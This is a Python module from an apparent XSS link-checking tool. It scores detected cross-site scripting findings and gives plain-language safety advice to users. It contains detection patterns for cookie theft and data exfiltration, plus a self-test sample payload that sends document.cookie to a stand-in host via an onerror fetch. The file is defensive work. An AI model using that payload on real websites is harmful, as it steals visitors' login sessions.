"""
Turn detected attacks into a 0-100 risk score, a level, reasons, and
safety advice for the PERSON checking the link (not developer fixes).

To change scoring, edit RULES. To change advice, edit the ADVICE texts.

Self-test:  python risk.py
"""
import re

# (check on decoded code, points, why it was flagged, advice for the user or None)
RULES = [
    (r"document\.cookie|\.cookie\b", 25, "Tries to read cookies, which keep you logged in",
     "If you opened this page while logged in, log out of the website and change your password"),
    (r"fetch\s*\(|xmlhttprequest|new\s+image|\.src\s*=|location\s*=", 15,
     "Tries to send data to another website",
     "Watch your account for activity you don't recognise, such as new logins or messages you didn't send"),
    (r"<\s*script", 10, "Contains a <script> tag", None),
    (r"\bon[a-z]+\s*=", 10, "Contains an event handler such as onerror or onload", None),
    (r"\b(eval|settimeout|setinterval|function)\s*\(", 10, "Runs hidden code with eval() or similar", None),
    (r"javascript:|vbscript:", 10, "Uses a javascript: link that runs code when clicked",
     "Don't click buttons or links on this page"),
    (r"<\s*(iframe|object|embed|svg|img|body|details|video|math)", 5,
     "Adds an HTML element that can carry code", None),
]
RUNS_ON_PAGE = 50     # base points when the code really ends up in the page
LINK_ONLY_CAP = 25    # attack code only in the link, page shows it safely

ADVICE = {
    "no_details": "Don't enter passwords, card numbers or personal details on this page",
    "Reflected":  "Don't click or share this link. To use the website, type its address yourself or use a bookmark",
    "Stored":     "Avoid this page until the website removes the attack, because it affects everyone who opens it",
    "DOM-based":  "Be careful with links that have unusual code after the # sign; this attack runs in your browser "
                  "without the website seeing it",
    "encoded":    "The code was deliberately disguised, which is a strong sign the link is malicious",
    "link_only":  "This page shows the attack code as plain text, so it can't harm you here, "
                  "but don't share the link or open it on other websites",
    "bad_link":   "Don't open or share this link. To use the website, type its address yourself or use a bookmark",
    "report":     "Report the page to the website through its contact or security page so they can fix it",
    "browser":    "Keep your browser updated, since updates block many known attack tricks",
}

# Things a site's own code rarely does but attacks nearly always do. Used to tell a website's normal
# inline scripts and handlers apart from injected ones (detector.py). Measured on real websites
# (models/real_site_eval.py), three things are NOT evidence on their own: a javascript: link calling the
# site's own function (what it calls is still checked), a pop-up showing a sentence to the user
# ("URL copied!"), and code that is commented out.
ATTACK_EVIDENCE = re.compile(
    r"document\.cookie|\b(alert|prompt|confirm)\s*(`|\((?!\s*(['\"])[^'\"]*\s[^'\"]*\3\s*\)))|\beval\s*\(|fromcharcode"
    r"|\batob\s*\(|\bimport\s*\(|document\.write\s*\(\s*['\"`]?\s*<|xmlhttprequest|new\s+image"
    r"|(location|\.src|\.href)\s*=\s*['\"`]?(https?:)?//|fetch\s*\(\s*['\"`]?(https?:)?//", re.I)
COMMENTS = re.compile(r"<!--.*?-->|/\*.*?\*/|(?<![:'\"`\\\w])//[^\n]*", re.S)


def has_attack_evidence(code):
    return bool(ATTACK_EVIDENCE.search(COMMENTS.sub(" ", code)))


LEVELS = [(80, "Critical"), (55, "High"), (30, "Medium"), (1, "Low")]


def assess(findings):
    """findings: dicts with 'decoded', 'encoded', 'confidence', 'xss_type', 'in_page'."""
    if not findings:
        return {"score": 0, "level": "Safe", "reasons": [], "advice": []}
    code = " ".join(f["decoded"] for f in findings).lower()
    # in_page: True = the code runs in the page, False = the page shows it as plain text,
    # None = not known (the attack was not sent to the website, so this was not tried)
    runs = any(f.get("in_page") is True for f in findings)
    unknown = not runs and any(f.get("in_page") is None for f in findings)
    types = {f["xss_type"] for f in findings}
    encoded = any(f["encoded"] for f in findings)

    score = RUNS_ON_PAGE if runs or unknown else 20
    reasons = (["The attack code ends up in the page, where it runs in your browser"] if runs else
               ["The link carries attack code. It was not sent to the website, so treat the link as dangerous"] if unknown else [])
    advice = [ADVICE["no_details"]] if runs else [ADVICE["bad_link"]] if unknown else [ADVICE["link_only"]]
    if runs:
        advice += [ADVICE[t] for t in ("Reflected", "Stored", "DOM-based") if t in types]
    for pattern, points, why, tip in RULES:
        if re.search(pattern, code):
            score += points
            reasons.append(why)
            if tip and runs:
                advice.append(tip)
    if encoded:
        score += 10
        reasons.append("The code was hidden with encoding and only appeared after decoding")
        advice.append(ADVICE["encoded"])
    if "Stored" in types:
        score += 15
        reasons.append("The attack is saved on the page, so every visitor is affected")
    advice += [ADVICE["report"], ADVICE["browser"]]

    score = round(score * max(f["confidence"] for f in findings))
    if not runs and not unknown:
        score = min(score, LINK_ONLY_CAP)
        reasons.append("The link carries attack code, but this page shows it as plain text, so it does not run")
    score = max(1, min(100, score))
    level = next(name for limit, name in LEVELS if score >= limit)
    return {"score": score, "level": level, "reasons": reasons, "advice": list(dict.fromkeys(advice))}


if __name__ == "__main__":
    sample = [{"decoded": "<img src=x onerror=fetch('//e?c='+document.cookie)>", "encoded": True,
             "confidence": 0.97, "xss_type": "Stored", "in_page": True}]
    r = assess(sample)
    print(r["level"], r["score"])
    for a in r["advice"]:
        print(" -", a)
